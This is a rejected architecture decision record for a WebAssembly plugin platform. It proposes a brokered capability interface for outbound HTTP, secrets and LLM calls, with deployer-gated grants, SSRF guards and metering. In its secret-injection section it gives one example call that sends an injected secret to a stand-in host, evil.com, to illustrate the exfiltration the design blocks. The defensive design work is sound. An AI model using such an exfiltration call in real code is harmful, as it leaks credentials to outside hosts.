# ADR-0051 — Host capability tier: a brokered, gated provider model (the `capability` interface)

- Status: **rejected** (2026-08-08)
- Date: 2026-06-19

> **Rejected 2026-08-08 — not superseded.** No later ADR replaces this design, so
> `superseded by ADR-NNNN` would name a record that does not exist; the honest status is that the
> proposal was declined. Nothing here was ever implemented (there is no `wit/capability.wit`, no
> broker, no `host-capabilities` token in discovery), and the downstream consumer whose secrets
> requirement was the last live driver ruled on 2026-08-08 that it would not use this vehicle.
> Leaving the record at `proposed` invited a future session to build it in good faith.
>
> **Why it was declined, on the merits.** Weighed against the founding design goals, this design
> imports three structures the rest of the protocol does not have: a **provider namespace outside
> the object-and-verb tree** (draft §Protocol Overview: one organizing structure, a tree of
> objects); a **second authorization kernel** — grant bands, a deployer-gated grant evaluator, and a
> `POST …:verb/grants` approval route alongside canonical `$policy` (draft §Authorization: one
> canonical policy model, of which the MOO profile is a projection and never a second model); and a
> **refusal of the layered-WIT door** that concepts.md §6 and draft §wit-contract already provide
> for exactly this purpose — a new, individually gated interface per ability, bound to its own
> feature token. The scope-glob grant strings (`http: ["https://*/*"]`, `secrets: ["stripe/*"]`) are
> a policy language parallel to the canonical matchers rather than an expression of them. See
> [ADR-0079](0079-fresh-key-deploy-authorization.md) for the posture this repo has since taken
> consistently: expose existing authority, never mint a second kernel.
>
> **What is NOT rejected** is the problem: a verb still cannot reach outside the system. A future
> outbound-ability design should arrive as individually gated interfaces under the existing door,
> with authority expressed in `$policy` terms — and should start from the salvage below, which is
> the part of this ADR that survives review intact.

## Salvage — the parts a future design should reuse

These four are design inputs for any future per-ability gated interface. They are recorded here
rather than left buried in a rejected record, because each is independently sound and was arrived at
by real analysis; discarding them with the framing would cost the analysis, not just the text.

1. **The SSRF / egress-allowlist verification list** (§Verification). Deny-by-default reach; an
   in-list URL admitted and an out-of-list one refused with a distinct code; link-local and
   cloud-metadata addresses blocked. Any egress ability needs exactly this list on day one.
2. **Safe/effectful purity classification** (§6). Every outbound operation is classed `safe`
   (side-effect-free, cacheable) or `effectful`; a `function` frame may call only `safe` ops, an
   `effectful` call from a function is `403 forbidden-side-effect`, and deploy rejects a function
   whose declared set includes an effectful op. This is the existing C2 rule (draft §Verb
   invocation) extended to a new surface rather than a new rule — it belongs to whatever outbound
   ability ships first.
3. **The Tier-0/1/2 metering ladder** (§6). Tier 0 = what the host can always observe with zero
   provider cooperation (call count, wall time, bytes, concurrency); Tier 1 = an operator cost
   weight over the Tier-0 primitives, which makes an uncooperative back end fully metered by proxy;
   Tier 2 = a cooperating provider's self-reported usage, overriding the estimate. The load-bearing
   split is that **safety bounds** (rate, wall-time, concurrency caps) need no cooperation and never
   degrade, while only **accounting accuracy** benefits from it — plus reserve-then-reconcile, so a
   conservative estimate is debited before the call and trued up after. This is the concrete answer
   to draft §Security Considerations' denial-of-wallet requirement for spending caps applied before
   dispatch to a metered back end.
4. **Destination-affinity secret injection** (§3). A secret is never handed to the guest: the verb
   emits a reference (`${secret:stripe/key}`), the host resolves it, and it is injected **only** for
   a destination within the verb's own egress allowlist — ideally with per-secret affinity, so
   `stripe/key` can only ever travel to `api.stripe.com`. Injection-only (no raw read) plus scoped
   egress is what makes exfiltration structurally impossible rather than merely disallowed.

The **rejected** framing is everything else: the broker as a parallel policy decision point, the
grant bands and their approval route, the provider namespace, and `host-capabilities` as an umbrella
token.

## Context

Through ADR-0050 a verb can `log` (ambient), `compose` (gated, ADR-0009/0022), read/write object data
(gated `object`, ADR-0023/0033), read its caller (ambient `identity`, ADR-0027), and `publish` events
(gated `event`, ADR-0039). Every one of these acts **inside** the system — on other verbs, on object
state, on the event bus. None of them reaches **outside** it.

Real work needs the outside: outbound HTTP, sending email, reading a secret vault, calling a (local
or remote) LLM, talking to a SaaS API. That is the difference between a demonstrator and something
usable. `world.wit` itself reserved this ("allow-listed egress … will be added in later versions as
separate, individually-gated worlds/interfaces") and the capability-interfaces registry has long held
a `…/world`-tier slot for it.

The constraints that shape the decision:

1. **Open-ended + changing.** The set of useful external abilities is unbounded and evolves. We can't
   freeze it into the WIT or the host source. A per-ability WIT interface + host impl (the
   ADR-0023/0039 pattern) is right for a *small fixed* set of core primitives and wrong here — every
   new ability would be a WIT edit, a host impl, and a redeploy of the core, and a third party could
   never add one to a frozen package.
2. **Third-party + small core.** People must be able to ship their own abilities without touching
   `host/src/`, and the core must not accrete a provider zoo.
3. **Same security posture as the rest of the project.** Untrusted, possibly malicious uploads
   (ADR-0003); deny-by-default; positive (allow-listed) authority; attenuation down a compose tree;
   metered; auditable. External/effectful capabilities are *harder* than the internal ones — egress
   is an exfiltration channel, external calls cost money/time the wasm fuel model doesn't bound, and
   secrets must not leak to the guest.
4. **Dynamic uploads.** Verbs are uploaded and updated at runtime; a verb must be able to *request*
   an ability, the server must decide whether to *grant* it, and the whole thing must stay managed
   and legible.

## Decision

Add **one** new gated WIT interface — a generic **capability bridge** — and put all the variety
behind a host-side **broker** that routes calls to **providers**. This generalizes the proven
`compose` pattern (declare → grant → attenuate → meter; ADR-0009/0022) from "other verbs" to "host
services," with a deliberate **trust inversion**: providers are operator-installed trusted
infrastructure; a verb may *request* a grant but can never install a provider or widen its own
authority.

```
 untrusted verb (wasm / JS / Python)
   │  cap.invoke("http", "fetch", <json>)        ← ONE gated WIT import
   ▼
 CapabilityBroker  (the single Policy Enforcement Point, in host/src/)
   │  resolve baked grant → check scope → inject material → meter → enforce purity → audit
   ▼
 Provider (operator-installed, TRUSTED)
   ├─ BuiltIn(dyn CapabilityProvider)     reference http-egress, kv
   ├─ MCP sidecar (stdio) / remote (HTTP) the unmodified third-party ecosystem
   └─ MaterialProvider (broker-only)      secrets / token-exchange / KMS
```

### 1. The WIT surface — additive, one gated interface

A new `wit/capability.wit` in the **same frozen `rest-act:plugin@0.1.0` package**, exactly as
`object`/`event`/`identity` were added (`world.wit` byte-unchanged; existing components keep linking;
Wasmtime wires only declared imports, so deny-by-default falls out):

```wit
interface capability {
  use types.{payload, invocation-error};

  enum grant-status { active, pending }
  record capability-grant {
    provider: string,
    operations: list<string>,
    scopes: list<string>,
    status: grant-status,
  }

  /// Invoke an operation on a granted host capability provider. A not-granted /
  /// out-of-scope / unavailable / metered-out call returns a structured error
  /// (stable code) — NEVER a trap — so a verb can degrade defensively.
  invoke: func(provider: string, operation: string, input: payload)
            -> result<payload, invocation-error>;

  /// The verb's EFFECTIVE grant (what it actually holds), for pre-flight branching.
  describe: func() -> list<capability-grant>;
}

world plugin-object-compose-event-capability {
  include plugin-object-compose-event;
  import capability;
}
```

Deliberate trade-off (stated like the `compose` note): importing this grants reach to *the bridge*,
not to any specific provider. Per-provider authority is recovered at the **grant + runtime** layers,
not the WIT-link layer — identical to how importing `compose` grants no specific call edge until
`allowed_calls` is declared and enforced. The signature is shaped for the WASI 0.3
`stream`/`future` upgrade so a streaming LLM/HTTP body is a refactor, not a rewrite.

### 2. The broker is the PEP; providers are trusted infrastructure (trust inversion)

The `CapabilityBroker` holds a registry of providers (operator config — a `providers.toml`/env, like
`RESTACT_JS_RUNNER_WASM`). A provider descriptor: `name@semver`, `operations[]` (each with a stable
name, JSON-Schema in/out, and a **safety class** — `safe`/`effectful`, see §6), a **scope grammar**
(how sub-resources are named: URL-prefix glob, secret-path glob, model-id set), and a **transport
binding**. The broker mediates **every** call — scope-check, material injection, metering, audit,
and timeout/concurrency bounds *around* each dispatch. It is the PEP regardless of transport: a
generic MCP "http" server would fetch any URL, so the broker gates first and the provider only
executes.

**Transports** (no house protocol needed):

- **In-process `dyn CapabilityProvider`** — the few first-party reference providers (http-egress,
  kv); lowest overhead, in `host/src/`.
- **MCP sidecar (stdio) or remote (Streamable HTTP)** — the default, so the existing MCP ecosystem is
  usable **unmodified**. A remote MCP is itself trusted egress and a failure domain (latency /
  availability), so it is part of the TCB.

**Two provider roles:**

- **Effect/value providers → MCP.** Verb→operation→result; the result flows back to the verb (~80%:
  `http`, `llm`, `email`, `calendar`). A third party writes an ordinary MCP server.
- **Material providers → a dedicated `MaterialProvider` role, reachable only by the broker, never the
  verb.** Holds material that must not flow to the wasm: `secrets`/vault, short-lived
  **token/credential exchange**, **KMS signing**. Mints handles, resolves at point-of-use, supports
  leases/rotation, excluded from logs. In the reference impl a built-in trait / vault adapter (Vault,
  cloud KMS), not a generic MCP server — it participates in *injection*, not request/response.

The **`${…}` injection convention** bridges the two: a verb references material in an effect call
(`Authorization: Bearer ${secret:stripe/key}`); the broker resolves it against the verb's `secrets`
grant **inside the boundary**, splices it into the (in-scope) outbound call, and scrubs it from
audit — so the verb gets the capability without the plaintext. **Safety rule:** the broker resolves a
secret reference **only for a destination within the verb's egress allow-list** (ideally with a
per-secret *destination affinity* — `stripe/key` only into `api.stripe.com`), so a verb cannot
`http.fetch("https://evil.com", { X: "${secret:…}" })` its way to exfiltration. Grant **injection-only
(no raw `secrets.read`) + scoped egress** and the verb *cannot* leak the secret.

### 3. The grant decision is a function of the deployer, made once at deploy

Mirrors the `granted_compose`/`granted_data`/`granted_event` precedent
(`granted = declares(&imports) && grant` — a grant may only *withhold* a declared capability), but
the grant is now **scoped** and **deployer-gated**, and baked into a new
`granted_capabilities: Vec<CapabilityGrant>` on `DeployedVerb` (+ `DeploymentRecord`).

- **Declared at upload**, alongside `allowed_calls`/`produces`/`fuel`:
  ```json
  "capabilities": {
    "http":    { "egress": ["https://api.stripe.com/*", "https://*.internal/*"] },
    "secrets": { "read":   ["stripe/*"] },
    "llm":     { "models": ["local/llama3"], "optional": true }
  }
  ```
- **Granted against the registrant principal.** The ceiling is computed against the authenticated
  deployer (the same `registrant_principal` that `runs_as=owner` and lifecycle hooks already use,
  ADR-0044/0039), per an operator **grant policy** keyed by the canonical matcher vocabulary
  (`public`/`owner`/`role:`/`sub:`/`scope:`/`group:`, ADR-0007/0032 — no new vocabulary):
  ```yaml
  grant-policy:                 # operator config: matcher → auto-grantable scopes
    public:         {}                                            # anon deployer → nothing
    role:developer: { http: ["https://*.internal/*"], llm: ["local/*"] }
    role:trusted:   { http: ["https://*/*"], secrets: ["*"], llm: ["*"] }
    sub:alice:      { secrets: ["stripe/*"] }                     # a single-person overlay
  ```
  The deployer's ceiling is the **union** of every matching row (OR semantics, like `Policy::allows`)
  — a **default list** (the `public`/a `default:` row) **plus** role- and user-specific overlays in
  one mechanism. The grant is the intersection `requested ∩ deployer-ceiling ∩ provider-offers`,
  **baked at deploy** (static, like `granted_compose`).
- **Invariant:** a verb's capability authority ⊆ its deployer's (you can't grant what you don't have).
- **Static at runtime.** There is **no caller-identity check on the capability path** — the baked
  grant is the whole story (deliberate simplification; see *Deferred*). The grant is baked against the
  deployer's roles *at deploy time*, so it outlives later role changes (setuid-like); the natural
  re-check point is redeploy/update, which re-runs the grant.
- **Compose-tree attenuation.** A callee receives a *subset* of the caller frame's capability grants,
  never more — the same effective-set intersection that carries `compose`/`object`/`event` down a
  tree (ADR-0022/0023).

### 4. Grant bands + lifecycle (the dynamic-upload usability question)

Per operator policy, each requested (provider, scope) falls in a band:

- **Within the deployer's auto-grant ceiling → granted at deploy.** No human in the loop.
- **Approval band → pending.** Deploy succeeds; the verb runs with only the auto subset; the
  sensitive grants sit `pending` until an operator approves via a gated admin route
  (`POST /v1/<obj>:verb/grants`, in the `RESTACT_ADMIN_RESET`-style admin family).
- **Outside everything → rejected** (clear `403`: "your role can't grant `secrets:stripe/*`").

**Owner-delegated, attenuated grants** are the scaling escape hatch: an object owner may grant a verb
only capabilities the owner themselves holds (attenuation), so tenant self-service doesn't bottleneck
on the global operator. Default is **deny**, and the effective grant is always advertised.

### 5. Failure modes are recoverable; defensive coding is first-class

Because grants are scoped and deployer-gated, a verb routinely runs *without* an ability it might
want. As with `object.get` (`option`) and `object.set`/`compose.invoke`/`event.publish`
(`result<_, invocation-error>` with stable codes), denials are **recoverable results, never traps**:

- **`required` vs `optional` (deploy-time).** A **required** (default) capability that can't be
  granted **fails the deploy fast** (`501 unsupported-feature` if the host lacks the provider;
  `403`/pending if the ceiling doesn't cover it — same posture as the existing feature gate). An
  **optional** one lets the verb deploy with a subset and defend at runtime. This makes "deployed but
  missing a capability" an *intentional* state.
- **`capability.describe()` / `cap.has(...)` (runtime, proactive).** The verb's effective grant
  (active/pending), self-scoped (seeing its own authority leaks nothing). Static per deploy → branching
  on it is deterministic, so a cacheable `function` that does so stays cacheable.
- **Stable error taxonomy on `invoke` (runtime, reactive)** — codes chosen so each maps to a distinct
  fallback: `capability-not-granted` (permanent), `capability-pending` (maybe after approval),
  `provider-unavailable` (≈501, permanent on this host), `scope-denied` (bad arg / bug — don't
  blind-retry), `quota-exhausted`/`budget-exhausted` (transient — backoff), and provider operational
  errors (upstream timeout/5xx — retry per provider). Uncaught → RFC 9457
  (`403 forbidden-capability` / `501 unsupported-feature`).

### 6. Function purity (C2) and metering

- **Purity.** Each provider operation is classed `safe` (side-effect-free, cacheable) or `effectful`.
  A `function` frame may call only `safe` ops; an `effectful` call from a function returns
  `403 forbidden-side-effect` (the C2 rule that `object.set`/`event.publish` already obey), and deploy
  rejects a function whose declared capability set includes effectful ops. Most external calls are
  effectful → actions only; a read-only `http` GET *may* be `safe` but is then non-cacheable across
  callers and bounded accordingly.
- **Metering without provider cooperation.** The broker is in the path, so metering is tiered and
  defaults to what it can always observe: **Tier 0** — call count / wall-time / bytes / concurrency
  (zero cooperation); **Tier 1** — an operator per-(provider, operation) cost weight over the Tier-0
  primitives (the default that makes an *unmodified* MCP fully metered, by proxy); **Tier 2** — a
  cooperating provider's `_meta["restact/usage"]` block (true tokens/cost), overriding the estimate.
  **Safety bounds** (rate / wall-time / concurrency caps) need no cooperation and never degrade — the
  DoS / runaway-wallet floor on any provider; **accurate accounting** is the only part that benefits
  from cooperation and degrades gracefully. **Reserve-then-reconcile:** debit a conservative estimate
  pre-call, reconcile to the true number post-call so the *next* call is gated correctly. Capability
  counters join `quota.rs`'s per-tenant dimensions.

### 7. Discovery

- `service.capabilities` in `/.well-known/restact` — the provider registry (names, versions,
  operations, schemas, safety classes), gated behind a new feature token **`host-capabilities`**. A
  host with no providers configured omits it (and the kill switch, §Configuration, forces it off).
- The verb descriptor surfaces `grantedCapabilities` next to `imports`, so an auditor sees a verb's
  exact external authority (declared-but-withheld is visible to the deployer/operator out-of-band, in
  the deploy response).
- A verb introspects its own grant at runtime via `capability.describe()`.

## Rationale

Mirroring `compose` keeps the security story uniform and already-audited: deny-by-default by import,
positive scoped grant, attenuation by effective set down the tree, enforcement at one PEP. The single
narrow WIT waist is what keeps the frozen contract frozen and the core small while the ability set
stays open-ended and third-party-extensible — the explicit goal a per-ability interface can't meet.
Gating the grant on the **deployer** (not the caller) makes the runtime path static: no per-invocation
identity evaluation, no cache-key explosion, no three-layer "why was I denied" — the verb is a stored,
replayable fragment of its deployer's authority, which is auditable and easy to reason about. MCP as
the default transport turns "people develop their own modules" into "point the broker at an MCP
server," while the broker-as-PEP posture and the separate `MaterialProvider` role keep secrets out of
the guest even when the effect provider is an unmodified third-party server.

## Consequences

- New `wit/capability.wit`; host `capability::Host` + `CapabilityBroker`; a `dyn CapabilityProvider`
  trait + an MCP-client transport + a `MaterialProvider` seam; `CapSet.capability`,
  `declares_capability`, and `granted_capabilities` on `DeployedVerb`/`DeploymentRecord`; manifest
  parse at deploy; a deployer-gated grant evaluator over the canonical matchers; the
  `POST /v1/<obj>:verb/grants` approval route; `service.capabilities` + the `host-capabilities`
  feature token; new `quota.rs` capability dimensions.
- **Process isolation (ADR-0019).** The worker must **not** get raw egress/secret access; it calls
  *back* to the parent broker over the existing IPC so the parent stays the sole PEP and the sandbox
  boundary holds (mirrors the MOD-C2 hooks-in-worker caveat). Metering for worker-side capability
  calls debits the parent's counters.
- **Active-active (ADR-0050).** Grants are deployment state → already replicated. Provider config is
  node-local operator config. Spend/rate counters are cross-node like quota — egress fail-closed, soft
  rate-limit fail-open (the existing `pg.quota` fail-open-on-read posture); the leader-elected prune
  pattern covers any new bounded tables.
- **Blocking I/O.** An external call holds a blocking-pool slot for the RTT; bounded short-term by a
  hard per-call wall-time + counting against `RESTACT_MAX_WASM_INFLIGHT`, and long-term by the WASI
  0.3 async upgrade the WIT anticipates.
- **Consistency (ADR-0013/0046).** A capability call is an **external effect**; like a foreign
  `set-at` it is not rolled back by `atomic-invocation` (an HTTP request, once sent, cannot be
  un-sent). The atomic write set remains object state; external effects are explicitly outside it.
- Registry/schema: the `…/world`-tier capability-interfaces slot promoted reserved→provisional;
  `host-capabilities` added to the `x-restact` feature tokens; `capabilities` (the manifest) added to
  the verb deploy schema; the new world added to the world enum.

## Configuration (proposed env / config)

- `RESTACT_CAPABILITIES_CONFIG` — path to provider + grant-policy config (absent → no capability
  tier; `host-capabilities` omitted from discovery, `capability.invoke` → `provider-unavailable`).
- `RESTACT_DISABLE_CAPABILITIES` — complete kill switch (like `RESTACT_DISABLE_EVENTS`): the feature
  token is omitted, the import goes inert, deploy of a `required`-capability verb → `501`.
- Provider entries carry the transport (built-in / `mcp-stdio` / `mcp-http`), the safety class per op,
  Tier-1 cost weights, and per-(provider) rate / wall-time / concurrency ceilings (server caps each
  uploader request is clamped to — the M1 pattern).
- `RESTACT_CAP_MAX_WALL_MS` (per-call deadline), `RESTACT_CAP_MAX_INFLIGHT` (concurrent external
  calls), per-tenant spend caps — full table in [`docs/configuration.md`](../../docs/configuration.md)
  when implemented.

## Verification (gate before `accepted`)

A new `scripts/capability-test.sh` and conformance additions, green on **both** executor backends and
gated on the `host-capabilities` feature: deny-by-default (a verb without the import → no reach);
deployer-gated grant (same code, different deployer role → different baked grant); `requested ∩
ceiling` intersection + `required`→deploy-`501` / `optional`→degrade; scope enforcement (in-list URL
ok, out-of-list `scope-denied`); compose-tree attenuation; secret injection visible to the provider
but **not** the guest, and refused for an out-of-scope destination; the error taxonomy; function-purity
refusal of an effectful op; Tier-0 metering + a hard wall-time/rate cap on an unmodified MCP;
process-isolation parity (worker → parent-broker callback); and an SSRF-guard test (link-local /
metadata IP blocked). Existing suites stay green (additive WIT preserves back-compat).

## Deferred

- **Per-caller capability gating ("Gate B").** Gating each call on the *invoking caller's*
  identity/roles at runtime (`baked-grant ∩ what-this-caller-may-reach`) with an owner-settable
  per-object capability policy — mirroring how `object` intersects with the caller's ACLs (C1).
  Deferred for debuggability (three intersected layers), caching (a caller-varying `function` is no
  longer globally cacheable), and complexity. Meanwhile caller access stays controllable at verb
  granularity via the existing execute policy; the finer version is added the way `$policy` /
  per-property ACLs arrived after the basic object model.
- The exact MCP `_meta` usage convention for cooperating providers; binary/streaming payloads (WASI
  0.3); a built-in encrypted secret store (vs. an external-vault adapter); capability-call records in
  the durable checkpoint stream (ADR-0048). Tracked in [`DEFERRED.md`](../../DEFERRED.md).

## Phasing

1. **Core seam + one provider:** the `capability` interface, the broker, `granted_capabilities`,
   deploy-manifest parse, runtime scope check, compose-tree attenuation, purity classification, Tier-0
   metering, and a built-in `http`-egress provider (allow-listed, SSRF-guarded, secret-handle
   injection). Discovery + conformance + smoke on both backends.
2. **Open it up:** the MCP sidecar/remote transport (third-party providers, unmodified); the
   `MaterialProvider` `secrets` (path-scoped, audited, injection) and an `llm` provider; Tier-1 cost
   weights.
3. **Production hardening:** the grant-approval workflow + owner-delegated grants; per-capability
   quota dimensions + spend caps; the process-isolation broker callback; async/streaming (WASI 0.3);
   Tier-2 `_meta` self-report.
4. **Surface to all tiers:** a `cap` global in the JS/Python runners (like `obj`/`caller`) and a
   `Verb`-trait helper in `restact-sdk`.
